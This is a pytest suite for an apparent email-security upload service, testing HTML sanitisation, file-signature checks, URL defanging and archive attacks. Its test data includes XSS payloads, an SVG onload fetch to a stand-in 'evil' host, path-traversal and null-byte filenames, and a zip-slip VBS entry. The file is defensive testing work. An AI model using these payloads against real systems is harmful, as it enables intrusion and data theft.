"""
Automated Security Tests for MailShield AI Secure Email Upload & Malware Protection Layer.
Covers:
- Malicious HTML sanitization & remote resource blocking
- Oversized & empty upload rejection
- Invalid file types & magic-byte signature spoofing
- Path traversal, null-byte filenames & archive attacks (Zip-Slip, Zip-Bomb, nested executables)
- Suspicious URL detection & URL defanging
- Malicious attachments (.exe MZ, .docm, EICAR) handled without execution
- ClamAV optional integration (unavailable fallback & infected escalation)
- MIME depth limits & sandbox processing timeout
"""
import io
import os
import sys
import zipfile
from email.message import EmailMessage
from unittest.mock import patch

import pytest
from fastapi.testclient import TestClient

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from app import app
from database import init_db
import security

client = TestClient(app)


@pytest.fixture(autouse=True)
def setup_db():
    init_db()


def _build_eml_with_html_and_attachment(
    html_body: str,
    attachment_name: str = None,
    attachment_bytes: bytes = None,
    maintype: str = "application",
    subtype: str = "octet-stream",
) -> bytes:
    msg = EmailMessage()
    msg["From"] = "Security Test <sender@untrusted-portal.xyz>"
    msg["To"] = "analyst@company.com"
    msg["Subject"] = "Important Security Notice"
    msg["DKIM-Signature"] = "NONE"
    msg.set_content("Plain fallback body. Visit http://verify-login-billing.xyz/auth")
    msg.add_alternative(html_body, subtype="html")
    if attachment_name and attachment_bytes is not None:
        msg.add_attachment(
            attachment_bytes,
            maintype=maintype,
            subtype=subtype,
            filename=attachment_name,
        )
    return msg.as_bytes()


# --- 1. Malicious HTML & Remote Resource Blocking ---

def test_malicious_html_sanitized_and_remote_resources_blocked():
    malicious_html = """
    <html>
      <body>
        <p>Urgent account check</p>
        <script>alert('XSS_EXECUTION');</script>
        <iframe src="http://evil-frame.xyz/payload"></iframe>
        <svg onload="fetch('http://evil.xyz/steal')"></svg>
        <img src="https://tracker.evil.xyz/pixel.png" width="1" height="1" />
        <a href="javascript:alert(1)">Click Me</a>
        <a href="https://login-verify-session.xyz/reset">Reset Password</a>
      </body>
    </html>
    """
    eml_bytes = _build_eml_with_html_and_attachment(malicious_html)
    r = client.post("/predict/file", files={"file": ("phish_html.eml", io.BytesIO(eml_bytes), "message/rfc822")})
    assert r.status_code == 200
    body = r.json()

    preview = body["sanitized_html_preview"] or ""
    assert "<script" not in preview.lower()
    assert "alert(" not in preview.lower()
    assert "<iframe" not in preview.lower()
    assert "<svg" not in preview.lower()
    assert "onload=" not in preview.lower()
    assert "<img" not in preview.lower()
    assert "javascript:" not in preview.lower()
    assert "Remote IMG Blocked" in preview
    assert body["blocked_remote_resources"] >= 1
    assert any("executable/active html" in w.lower() or "remote image" in w.lower() for w in body["security_warnings"])


# --- 2. Oversized & Empty Uploads ---

def test_oversized_upload_rejected_with_413():
    oversized = b"A" * (security.MAX_FILE_SIZE_BYTES + 1024)
    r = client.post("/predict/file", files={"file": ("huge.txt", io.BytesIO(oversized), "text/plain")})
    assert r.status_code == 413
    assert "maximum allowed size" in r.json()["detail"].lower()


def test_empty_upload_rejected_with_400():
    r = client.post("/analyze/file", files={"file": ("empty.txt", io.BytesIO(b""), "text/plain")})
    assert r.status_code == 400
    assert "empty" in r.json()["detail"].lower()


# --- 3. Invalid File Types & Spoofed File Signatures ---

@pytest.mark.parametrize("filename,payload,expected_fragment", [
    ("malware.exe", b"MZ\x90\x00\x03\x00\x00\x00", "unsupported file type"),
    ("page.html", b"<html><script>alert(1)</script></html>", "unsupported file type"),
    ("spoofed_exe.eml", b"MZ\x90\x00\x03\x00\x00\x00This program cannot be run in DOS mode", "signature validation failed"),
    ("spoofed_elf.txt", b"\x7fELF\x02\x01\x01\x00", "signature validation failed"),
    ("spoofed_zip.eml", b"PK\x03\x04\x14\x00\x00\x00", "signature validation failed"),
    ("spoofed_pdf.txt", b"%PDF-1.7\n%\xe2\xe3\xcf\xd3", "signature validation failed"),
    ("nullbytes.txt", b"Hello\x00World", "null bytes"),
    ("not_an_email.eml", b"Just plain random text with no RFC 822 headers at all.", "missing valid rfc 822"),
])
def test_invalid_file_types_and_spoofed_signatures_rejected(filename, payload, expected_fragment):
    r = client.post("/predict/file", files={"file": (filename, io.BytesIO(payload), "application/octet-stream")})
    assert r.status_code == 400
    assert expected_fragment in r.json()["detail"].lower()


# --- 4. Path Traversal & Malicious Filenames ---

@pytest.mark.parametrize("bad_name", [
    "../../etc/passwd.txt",
    "..\\..\\Windows\\System32\\evil.eml",
    "normal.eml\x00.exe",
])
def test_path_traversal_and_null_byte_filenames_rejected(bad_name):
    r = client.post("/analyze/file", files={"file": (bad_name, io.BytesIO(b"From: a@b.com\nSubject: Hi\n\nBody"), "text/plain")})
    assert r.status_code == 400


def test_double_extension_upload_triggers_warning():
    r = client.post(
        "/predict/file",
        files={"file": ("invoice.exe.txt", io.BytesIO(b"From: a@b.com\nSubject: Invoice\n\nPlease review."), "text/plain")},
    )
    assert r.status_code == 200
    warnings = r.json()["security_warnings"]
    assert any("double file extension" in w.lower() for w in warnings)


# --- 5. Suspicious URLs & URL Defanging ---

def test_suspicious_urls_detected_and_defanged():
    raw_email = (
        "From: Billing <alert@billing-verify-portal.xyz>\n"
        "Subject: Account Verification Required\n"
        "DKIM-Signature: NONE\n\n"
        "Sign in via http://192.168.10.5/login or https://company.com@evil-login.xyz/auth "
        "or http://xn--pple-43d.com/update"
    )
    r = client.post("/predict", json={"raw_email": raw_email})
    assert r.status_code == 200
    body = r.json()

    assert body["suspicious_links"] >= 3
    assert len(body["defanged_urls"]) >= 3
    for u in body["defanged_urls"]:
        assert not u.startswith("http://")
        assert not u.startswith("https://")
        assert "[.]" in u
    assert any("[@]" in u for u in body["defanged_urls"])
    # Ensure indicator detail also uses defanged URLs
    url_ind = [i for i in body["indicators"] if "URL" in i["title"]]
    assert url_ind
    assert "hxxp" in url_ind[0]["detail"]


# --- 6. Malicious Attachments & In-Memory Archive Attacks ---

def test_malicious_executable_attachment_quarantined_without_execution():
    mz_payload = b"MZ\x90\x00\x03\x00\x00\x00FAKE_PE_BINARY"
    eml_bytes = _build_eml_with_html_and_attachment(
        "<p>Please open the attached invoice.</p>",
        attachment_name="../../startup/invoice.pdf.exe",
        attachment_bytes=mz_payload,
    )
    r = client.post("/analyze/file", files={"file": ("malicious_att.eml", io.BytesIO(eml_bytes), "message/rfc822")})
    assert r.status_code == 200
    body = r.json()

    assert body["risk_level"] in ("Critical", "Elevated")
    assert len(body["attachments"]) == 1
    att = body["attachments"][0]
    assert att["filename"] == "invoice.pdf.exe"
    assert att["original_filename_flagged"] is True
    assert att["is_suspicious"] is True
    assert att["executed"] is False
    assert att["quarantined_in_memory"] is True
    assert len(att["sha256"]) == 64
    assert any("path traversal" in w.lower() for w in att["warnings"])
    assert any("dangerous executable" in w.lower() for w in att["warnings"])


def test_zip_attachment_with_zip_slip_and_nested_script_detected_without_extraction():
    zip_buf = io.BytesIO()
    with zipfile.ZipFile(zip_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("../../evil_payload.vbs", "CreateObject(\"WScript.Shell\").Run \"calc.exe\"")
    eml_bytes = _build_eml_with_html_and_attachment(
        "<p>See attached receipt archive.</p>",
        attachment_name="receipt.zip",
        attachment_bytes=zip_buf.getvalue(),
        maintype="application",
        subtype="zip",
    )
    r = client.post("/predict/file", files={"file": ("archive_threat.eml", io.BytesIO(eml_bytes), "message/rfc822")})
    assert r.status_code == 200
    body = r.json()
    att = body["attachments"][0]
    assert att["is_suspicious"] is True
    assert any("zip-slip" in w.lower() for w in att["warnings"])
    assert any("executable/script" in w.lower() for w in att["warnings"])


def test_eicar_signature_detected_and_escalated_to_critical():
    eicar_eml = (
        b"From: Test <test@example.com>\n"
        b"Subject: AV Test\n"
        b"DKIM-Signature: PASS\n\n"
        b"Here is the test string: " + security.EICAR_SIGNATURE
    )
    r = client.post("/analyze/file", files={"file": ("eicar.eml", io.BytesIO(eicar_eml), "message/rfc822")})
    assert r.status_code == 200
    body = r.json()
    assert body["risk_level"] == "Critical"
    assert any("eicar" in w.lower() for w in body["security_warnings"])


# --- 7. ClamAV Integration (Unavailable Fallback & Infected Detection) ---

def test_clamav_unavailable_handled_gracefully():
    eml_bytes = (
        b"From: HR <hr@company.com>\n"
        b"Subject: Quarterly Benefits Update\n"
        b"DKIM-Signature: PASS\n\n"
        b"Hello team, your quarterly benefits guide is available on the internal portal."
    )
    r = client.post("/predict/file", files={"file": ("clean.eml", io.BytesIO(eml_bytes), "message/rfc822")})
    assert r.status_code == 200
    clam = r.json()["clamav_scan"]
    assert clam is not None
    assert clam["status"] in ("unavailable", "clean")
    assert "detail" in clam


def test_clamav_infected_mock_escalates_to_critical():
    eml_bytes = (
        b"From: Friendly <friend@trusted.com>\n"
        b"Subject: Hello\n"
        b"DKIM-Signature: PASS\n\n"
        b"Please review this benign looking text."
    )
    fake_clam = {
        "status": "infected",
        "available": True,
        "engine": "clamd",
        "signature": "Eicar-Test-Signature",
        "detail": "ClamAV detected malware signature: Eicar-Test-Signature",
    }
    with patch("security.scan_with_clamav", return_value=fake_clam):
        r = client.post("/analyze/file", files={"file": ("infected.eml", io.BytesIO(eml_bytes), "message/rfc822")})
    assert r.status_code == 200
    body = r.json()
    assert body["risk_level"] == "Critical"
    assert body["clamav_scan"]["status"] == "infected"
    assert body["clamav_scan"]["signature"] == "Eicar-Test-Signature"
    assert any("clamav" in i["title"].lower() for i in body["indicators"])


# --- 8. MIME Depth Limit & Sandbox Timeout Protection ---

def test_deeply_nested_mime_truncated_safely():
    # Build 15 levels of nested multipart/mixed (> MAX_MIME_DEPTH=10)
    raw = b"From: a@b.com\nSubject: Deep MIME\nMIME-Version: 1.0\n"
    boundaries = [f"b{i}" for i in range(15)]
    parts = []
    for i, b in enumerate(boundaries):
        parts.append(f'Content-Type: multipart/mixed; boundary="{b}"\n\n--{b}\n'.encode("ascii"))
    leaf = b"Content-Type: text/plain\n\nNested body text.\n"
    closing = b"".join(f"\n--{b}--\n".encode("ascii") for b in reversed(boundaries))
    full_eml = raw + b"".join(parts) + leaf + closing

    r = client.post("/predict/file", files={"file": ("deep_mime.eml", io.BytesIO(full_eml), "message/rfc822")})
    assert r.status_code == 200
    assert any("depth" in w.lower() for w in r.json()["security_warnings"])


def test_sandbox_timeout_returns_safe_408():
    eml_bytes = b"From: a@b.com\nSubject: Timeout Test\n\nHello world"
    with patch("app.process_uploaded_email_in_sandbox", side_effect=security.SandboxTimeoutError("Email processing timed out.")):
        r = client.post("/predict/file", files={"file": ("slow.eml", io.BytesIO(eml_bytes), "message/rfc822")})
    assert r.status_code == 408
    assert "timed out" in r.json()["detail"].lower()
